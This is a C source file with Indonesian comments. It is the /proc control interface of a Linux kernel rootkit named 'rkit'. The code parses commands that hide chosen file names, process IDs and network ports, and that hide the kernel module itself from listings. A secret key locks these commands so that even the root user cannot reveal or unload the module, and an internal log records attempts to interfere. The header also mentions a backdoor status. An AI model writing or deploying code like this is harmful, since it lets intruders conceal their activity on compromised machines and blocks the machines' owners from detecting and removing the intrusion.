/*
 * ctl_proc.c — interface runtime lewat /proc/rkit (tulis perintah).
 *
 * Format tulis (satu perintah per write):
 *   hide <nama>        unhide <nama>
 *   hidepid <pid>      unhidepid <pid>
 *   hideport <port>    unhideport <port>
 *   modhide            modshow   (self-hide modul — modshow SEBELUM rmmod!)
 *   log                (honeypot: baca berikutnya menampilkan log aktivitas)
 *   logclr             (honeypot: bersihkan log)
 *   status             (kembali menampilkan status setelah log)
 *
 * KEAMANAN: sejak hardening anti-root, SEMUA perintah di atas (kecuali
 * "key") dan pembacaan status hanya diterima dari PID yang sudah auth
 * via "key <hex32>" — root saja TIDAK cukup (gerbang rmmod + anti-tamper).
 *
 * Format baca (rkit status): daftar tersembunyi + status modul/backdoor.
 *
 * Catatan: daftar yang ditulis via CLI (control/cli/rkit) juga disimpan
 * ke /var/lib/rkit/state agar pulih saat reboot (lihat tools/rkit-load.sh).
 * Menulis langsung ke /proc/rkit TIDAK menyimpan state.
 *
 * Era legacy_4x memakai module parameter saja.
 */
#include <linux/module.h>
#include <linux/proc_fs.h>
#include <linux/uaccess.h>
#include <linux/string.h>
#include <linux/kernel.h>
#include <linux/version.h>
#include <linux/fs.h>
#include <linux/ctype.h>
#include "rkit.h"

/* auth untuk path-protect (protect_p.c): "key <hex32>" */
int p6_auth_cmd(const char *arg);
/* cek apakah PID+rantai parent sedang auth — dipakai gerbang modshow */
int p6_owner(void);

static struct proc_dir_entry *g_proc;
static char g_status[768];
static char g_hpbuf[32768];	/* buffer baca honeypot (256 event) */
static int g_view;		/* 0=status, 1=honeypot (sekali baca) */

static ssize_t rkit_read(struct file *f, char __user *ubuf,
			 size_t count, loff_t *ppos)
{
	(void)f;
	/* status (daftar hide) hanya untuk PID auth — root saja tak cukup:
	 * bocornya daftar = petunjuk nama path tersembunyi buat attacker */
	if (!p6_owner())
		return -EPERM;
	/* view honeypot: "echo log > /proc/rkit" lalu cat -> isi log;
	 * setelah EOF kembali ke status otomatis */
	if (g_view == 1) {
		int n = hp_dump(g_hpbuf, sizeof(g_hpbuf));
		int r = simple_read_from_buffer(ubuf, count, ppos,
						g_hpbuf, n);

		if (r == 0)
			g_view = 0;
		return r;
	}
	rk_list_status(g_status, sizeof(g_status));
	return simple_read_from_buffer(ubuf, count, ppos,
				       g_status, strlen(g_status));
}

static ssize_t rkit_write(struct file *f, const char __user *ubuf,
			  size_t count, loff_t *ppos)
{
	char kbuf[128], *cmd, *arg;
	size_t n = count < sizeof(kbuf) - 1 ? count : sizeof(kbuf) - 1;
	int ret = 0;

	(void)f;
	(void)ppos;
	if (copy_from_user(kbuf, ubuf, n))
		return -EFAULT;
	kbuf[n] = '\0';
	if (n && kbuf[n - 1] == '\n')
		kbuf[n - 1] = '\0';

	cmd = kbuf;
	while (*cmd == ' ')
		cmd++;
	arg = strchr(cmd, ' ');
	if (arg) {
		*arg = '\0';
		arg++;
		while (*arg == ' ')
			arg++;
	} else {
		arg = "";
	}

	/* GERBANG TOTAL: semua perintah kecuali "key" butuh auth.
	 * Root saja TIDAK cukup — tanpa key: hide/unhide/modshow/modhide
	 * semua ditolak (anti-removal & anti-tamper dari user root).
	 * Honeypot: penolakan tercatat — siapa mencoba apa tanpa key. */
	if (strcmp(cmd, "key") != 0 && !p6_owner()) {
		hp_log("CMD-DENIED", cmd);
		return -EPERM;
	}
	/* audit: perintah yang diterima (key TIDAK dicatat — rahasia) */
	if (strcmp(cmd, "key") != 0 && strcmp(cmd, "log") != 0)
		hp_log("CMD", cmd);

	if (strcmp(cmd, "hide") == 0)
		ret = rk_list_add_name(arg);
	else if (strcmp(cmd, "unhide") == 0)
		ret = rk_list_del_name(arg);
	else if (strcmp(cmd, "hidepid") == 0 && arg[0])
		ret = rk_list_add_pid(simple_strtoul(arg, NULL, 10));
	else if (strcmp(cmd, "unhidepid") == 0 && arg[0])
		ret = rk_list_del_pid(simple_strtoul(arg, NULL, 10));
	else if (strcmp(cmd, "hideport") == 0 && arg[0]) {
		unsigned long p = simple_strtoul(arg, NULL, 10);
		ret = (p && p <= 65535) ? rk_list_add_port((u16)p) : -EINVAL;
	} else if (strcmp(cmd, "unhideport") == 0 && arg[0]) {
		unsigned long p = simple_strtoul(arg, NULL, 10);
		ret = (p && p <= 65535) ? rk_list_del_port((u16)p) : -EINVAL;
	} else if (strcmp(cmd, "modhide") == 0)
		ret = rk_modhide_hide();
	else if (strcmp(cmd, "modshow") == 0)
		/* gerbang rmmod: modshow hanya untuk PID yang sudah
		 * auth key — root saja TIDAK cukup untuk unload modul */
		ret = p6_owner() ? rk_modhide_show() : -EPERM;
	else if (strcmp(cmd, "key") == 0 && arg[0])
		ret = p6_auth_cmd(arg);
	else if (strcmp(cmd, "log") == 0)
		g_view = 1;
	else if (strcmp(cmd, "logclr") == 0) {
		hp_clear();
		hp_log("CMD", "logclr");	/* jejak penghapusan log ikut tercatat */
		g_view = 0;
	} else if (strcmp(cmd, "status") == 0)
		g_view = 0;
	else
		ret = -EINVAL;

	return ret ? ret : (ssize_t)count;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,6,0)

/* ---- cabang A: kernel >=5.6 memakai struct proc_ops ---- */
static const struct proc_ops rkit_ops = {
	.proc_read  = rkit_read,
	.proc_write = rkit_write,
	.proc_lseek = default_llseek,
};

int rk_ctl_init(void)
{
	g_proc = proc_create("rkit", 0600, NULL, &rkit_ops);
	if (!g_proc) {
		pr_err("rkit: gagal buat /proc/rkit\n");
		return -ENOMEM;
	}
	pr_info("rkit: interface /proc/rkit aktif (0600)\n");
	return 0;
}

#else /* kernel5.0 -5.5: struct file_operations ---- */

static const struct file_operations rkit_ops = {
	.owner  = THIS_MODULE,
	.read   = rkit_read,
	.write  = rkit_write,
	.llseek = default_llseek,
};

int rk_ctl_init(void)
{
	g_proc = proc_create("rkit", 0600, NULL, &rkit_ops);
	if (!g_proc) {
		pr_err("rkit: gagal buat /proc/rkit\n");
		return -ENOMEM;
	}
	pr_info("rkit: interface /proc/rkit aktif (0600)\n");
	return 0;
}

#endif /* LINUX_VERSION_CODE >=5.6 */

void rk_ctl_exit(void)
{
	if (g_proc) {
		proc_remove(g_proc);
		g_proc = NULL;
	}
}
